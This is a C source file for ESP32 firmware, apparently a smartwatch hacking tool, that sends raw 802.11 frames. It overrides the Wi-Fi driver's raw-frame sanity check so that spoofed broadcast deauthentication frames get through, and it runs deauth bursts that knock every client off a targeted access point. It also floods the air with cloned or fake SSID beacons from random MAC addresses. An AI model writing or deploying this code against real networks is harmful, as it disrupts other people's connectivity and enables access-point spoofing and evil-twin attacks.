#include "wifi_tools.h"
#include "network_ctl.h"
#include "ui_unlocked.h"
#include "board_config.h"

#include "esp_log.h"
#include "esp_random.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include <string.h>
#include <stdio.h>

// ------------------------------------------------------------
// Raw 802.11 transmitter (esp_wifi_80211_tx): deauth bursts and
// beacon cloning, driven by a small worker task so the LVGL task
// never blocks. Frames are plain MPDUs (no radiotap, no FCS -
// the hardware appends it).
// ------------------------------------------------------------

static const char *TAG = "WIFITOOLS";

// The closed-source WiFi lib refuses to transmit raw deauth frames
// (subtype 0xC0) from esp_wifi_80211_tx() - it runs every raw frame
// through this weak sanity-check hook and drops the frame with
// "wifi: unsupport frame type: 0c0" (observed: exactly one error per
// attempted frame, 0 frames ever sent). Providing a strong definition
// overrides the weak one in libnet80211.a - the standard raw-injection
// bypass (wsl_bypasser). With it, ALL raw frames pass unchanged.
int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3)
{
    (void)arg; (void)arg2; (void)arg3;
    return 0;
}

#define DEAUTH_BURST_FRAMES  8    // frames per burst
#define DEAUTH_BURST_MS      100  // pause between bursts
#define BEACON_FRAME_MS      30   // pacing between beacons
#define BEACON_CYCLE_MS      100  // pause between cycles

// Generic (novelty) SSIDs for the beacon tool.
static const char *s_generic_ssids[] = {
    "iPhone Hotspot",
    "M4NT1S",
    "Minecraft Server WiFi",
    "GTA VI Hotspot",
};
#define GENERIC_SSID_COUNT (sizeof(s_generic_ssids) / sizeof(s_generic_ssids[0]))

static TaskHandle_t s_task;
static volatile bool s_run;      // worker runs while set
static volatile int  s_mode;     // 0 = idle, 1 = deauth, 2 = ssid beacon, 3 = generic beacon
// Acknowledgement flag: the worker clears it only after it has left the TX
// loop, let the last raw frame drain, and turned promiscuous mode off.
// Stop calls wait on it (bounded) so the radio is quiescent when they return.
static volatile bool s_worker_active;
static uint32_t s_frames_sent;

static uint8_t s_deauth_bssid[6];
static uint8_t s_deauth_channel;
static char    s_beacon_ssid[33];
static uint8_t s_beacon_channel;
static uint8_t s_beacon_copies = 1;

bool wifi_tools_deauth_active(void) { return s_mode == 1; }
bool wifi_tools_beacon_active(void) { return s_mode == 2 || s_mode == 3; }
uint32_t wifi_tools_frames_sent(void) { return s_frames_sent; }

// Count a transmitted frame or log a rejected one (throttled - bursts
// would otherwise flood the console).
static void tx_count(esp_err_t tx_rc)
{
    if (tx_rc == ESP_OK) {
        s_frames_sent++;
        return;
    }
    static int s_err_count;
    if (s_err_count++ % 16 == 0) {
        ESP_LOGW(TAG, "esp_wifi_80211_tx failed: %s", esp_err_to_name(tx_rc));
    }
}

// ------------------------------------------------------------
// Frame builders
// ------------------------------------------------------------

// Deauth, broadcast destination = every associated client of the AP.
static size_t build_deauth(uint8_t *buf, const uint8_t bssid[6])
{
    static const uint8_t bc[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
    buf[0] = 0xC0; buf[1] = 0x00;      // FC: mgmt, subtype 12 (deauth)
    buf[2] = 0x00; buf[3] = 0x00;      // duration
    memcpy(buf + 4, bc, 6);            // addr1: destination (clients)
    memcpy(buf + 10, bssid, 6);        // addr2: source (the AP)
    memcpy(buf + 16, bssid, 6);        // addr3: BSSID
    buf[22] = 0x00; buf[23] = 0x00;    // sequence control
    buf[24] = 0x07; buf[25] = 0x00;    // reason: class 3 from nonassociated
    return 26;
}

// Beacon announcing `ssid` from `src` on `channel`.
static size_t build_beacon(uint8_t *buf, const char *ssid, uint8_t channel,
                           const uint8_t src[6])
{
    size_t ssid_len = strlen(ssid);
    if (ssid_len > 32) {
        ssid_len = 32;
    }
    size_t i = 0;
    buf[i++] = 0x80; buf[i++] = 0x00;  // FC: mgmt, subtype 8 (beacon)
    buf[i++] = 0x00; buf[i++] = 0x00;  // duration
    memset(buf + i, 0xFF, 6); i += 6;  // addr1: broadcast
    memcpy(buf + i, src, 6); i += 6;   // addr2: transmitter
    memcpy(buf + i, src, 6); i += 6;   // addr3: BSSID
    buf[i++] = 0x00; buf[i++] = 0x00;  // sequence control
    memset(buf + i, 0, 8); i += 8;     // timestamp
    buf[i++] = 0x64; buf[i++] = 0x00;  // beacon interval: 100 TUs
    buf[i++] = 0x11; buf[i++] = 0x04;  // capability: ESS, short preamble
    // SSID IE
    buf[i++] = 0x00; buf[i++] = (uint8_t)ssid_len;
    memcpy(buf + i, ssid, ssid_len); i += ssid_len;
    // Supported rates IE (1, 2, 5.5, 11, 6, 12, 24 Mbps)
    static const uint8_t rates[] = { 0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x0C, 0x18, 0x30, 0x60 };
    memcpy(buf + i, rates, sizeof(rates)); i += sizeof(rates);
    // DS parameter set: channel
    buf[i++] = 0x03; buf[i++] = 0x01; buf[i++] = channel;
    return i;
}

// ------------------------------------------------------------
// Worker
// ------------------------------------------------------------

static void wifi_tools_task(void *arg)
{
    (void)arg;
    uint8_t buf[196];
    bool promisc = false;

    for (;;) {
        if (!s_run) {
            if (promisc) {
                // Give the last raw frame time to drain before tearing the
                // sniffer mode down. Disabling promiscuous mode while a
                // beacon/deauth is still in flight wedges the driver
                // (watch freezes with no panic output and only recovers on
                // a power cycle).
                vTaskDelay(pdMS_TO_TICKS(BEACON_CYCLE_MS));
                esp_wifi_set_promiscuous(false);
                promisc = false;
            }
            s_worker_active = false;
            vTaskDelay(pdMS_TO_TICKS(200));
            continue;
        }

        s_worker_active = true;

        if (!promisc) {
            esp_wifi_set_promiscuous(true);
            promisc = true;
        }

        if (s_mode == 1) {
            esp_wifi_set_channel(s_deauth_channel, WIFI_SECOND_CHAN_NONE);
            size_t len = build_deauth(buf, s_deauth_bssid);
            for (int i = 0; i < DEAUTH_BURST_FRAMES && s_run; i++) {
                tx_count(esp_wifi_80211_tx(WIFI_IF_STA, buf, (int)len, false));
                vTaskDelay(pdMS_TO_TICKS(2));
            }
            vTaskDelay(pdMS_TO_TICKS(DEAUTH_BURST_MS));
        } else if (s_mode == 2) {
            // Single-SSID clone with N copies per cycle.
            esp_wifi_set_channel(s_beacon_channel, WIFI_SECOND_CHAN_NONE);
            uint8_t src[6];
            if (esp_wifi_get_mac(WIFI_IF_STA, src) != ESP_OK) {
                memset(src, 0x02, 6);
            }
            size_t len = build_beacon(buf, s_beacon_ssid, s_beacon_channel, src);
            for (int c = 0; c < s_beacon_copies && s_run; c++) {
                tx_count(esp_wifi_80211_tx(WIFI_IF_STA, buf, (int)len, false));
                vTaskDelay(pdMS_TO_TICKS(BEACON_FRAME_MS));
            }
            vTaskDelay(pdMS_TO_TICKS(BEACON_CYCLE_MS));
        } else if (s_mode == 3) {
            // Generic: predefined SSIDs, fresh random MAC each cycle.
            // Park the radio on the announced channel so phones scanning
            // ch1 actually hear the beacons (the DS IE alone is not
            // enough - the transmitter must be on that channel too).
            esp_wifi_set_channel(s_beacon_channel, WIFI_SECOND_CHAN_NONE);
            for (size_t i = 0; i < GENERIC_SSID_COUNT && s_run; i++) {
                uint8_t src[6];
                esp_fill_random(src, sizeof(src));
                src[0] = (uint8_t)((src[0] & 0x3F) | 0x40); // locally administered
                size_t len = build_beacon(buf, s_generic_ssids[i],
                                          s_beacon_channel, src);
                for (int c = 0; c < s_beacon_copies && s_run; c++) {
                    tx_count(esp_wifi_80211_tx(WIFI_IF_STA, buf, (int)len, false));
                    vTaskDelay(pdMS_TO_TICKS(BEACON_FRAME_MS));
                }
            }
            vTaskDelay(pdMS_TO_TICKS(BEACON_CYCLE_MS));
        } else {
            s_run = false;
        }
    }
}

// ------------------------------------------------------------
// Public API
// ------------------------------------------------------------

static esp_err_t tools_start(int mode, const uint8_t bssid[6], uint8_t channel)
{
    // esp_wifi_get_mode(NULL) always returns ESP_ERR_INVALID_ARG, so the
    // old check silently blocked every start. Ask the network controller
    // whether the radio is actually up instead.
    if (!network_wifi_is_active()) {
        return ESP_ERR_INVALID_STATE;
    }
    // A scan in progress holds driver locks that esp_wifi_set_promiscuous /
    // esp_wifi_set_channel / esp_wifi_80211_tx also need; starting raw TX
    // while a scan was running deadlocked the driver (watch frozen until
    // power cycle). Cancel any scan first.
    esp_wifi_scan_stop();
    if (s_task == NULL) {
        if (xTaskCreate(wifi_tools_task, "wifitools", 6144, NULL, 3, &s_task) != pdPASS) {
            return ESP_ERR_NO_MEM;
        }
    }
    s_mode = mode;
    s_run = true;
    if (mode == 1 && bssid) {
        memcpy(s_deauth_bssid, bssid, 6);
        s_deauth_channel = channel;
    }
    ESP_LOGI(TAG, "started mode %d (frames sent so far: %lu)",
             mode, (unsigned long)s_frames_sent);
    return ESP_OK;
}

esp_err_t wifi_tools_deauth_start(const uint8_t bssid[6], uint8_t channel)
{
    if (bssid == NULL || channel < 1 || channel > 13) {
        return ESP_ERR_INVALID_ARG;
    }
    return tools_start(1, bssid, channel);
}

esp_err_t wifi_tools_beacon_start_ssid(const char *ssid, uint8_t channel,
                                       uint8_t copies)
{
    if (ssid == NULL || ssid[0] == '\0' || channel < 1 || channel > 13) {
        return ESP_ERR_INVALID_ARG;
    }
    snprintf(s_beacon_ssid, sizeof(s_beacon_ssid), "%s", ssid);
    s_beacon_channel = channel;
    s_beacon_copies = copies ? copies : 1;
    esp_err_t err = tools_start(2, NULL, channel);
    if (err != ESP_OK) {
        ui_log_append("Beacon: Wi-Fi is off - turn it on first");
    }
    return err;
}

esp_err_t wifi_tools_beacon_start_generic(uint8_t copies)
{
    s_beacon_channel = 1; // channel 1 has the widest client coverage
    s_beacon_copies = copies ? copies : 1;
    esp_err_t err = tools_start(3, NULL, s_beacon_channel);
    if (err != ESP_OK) {
        ui_log_append("Beacon: Wi-Fi is off - turn it on first");
    }
    return err;
}

static void tools_stop(int mode)
{
    if (s_mode == mode) {
        s_mode = 0;
        s_run = false;
        // Wait (bounded) until the worker has left the TX loop, drained the
        // last raw frame and turned promiscuous mode off. Returning earlier
        // let the next Wi-Fi call (scan, connect, Wi-Fi off, driver
        // de-init) race the still-quiescing worker and deadlock the driver -
        // the same lock contention the scan guard in tools_start works
        // around, observed as a total watch freeze until power cycle.
        int waited_ms = 0;
        while (s_worker_active && waited_ms < 1000) {
            vTaskDelay(pdMS_TO_TICKS(20));
            waited_ms += 20;
        }
        ESP_LOGI(TAG, "stopped (total frames: %lu)",
                 (unsigned long)s_frames_sent);
    }
}

void wifi_tools_deauth_stop(void)  { tools_stop(1); }
void wifi_tools_beacon_stop(void)
{
    // Stop both beacon flavours - the generic set runs as mode 3 and
    // was previously unstoppable (its Stop button silently did nothing).
    tools_stop(2);
    tools_stop(3);
}

// Stop every raw-transmission tool and wait for the worker to quiesce.
// Called before Wi-Fi teardown (stop/de-init) so esp_wifi_stop() can never
// race an in-flight raw frame or an enabled sniffer mode.
void wifi_tools_stop_all(void)
{
    // Each tools_stop() waits for the worker to quiesce if that mode was
    // the active one, so try all three.
    tools_stop(1);
    tools_stop(2);
    tools_stop(3);
}
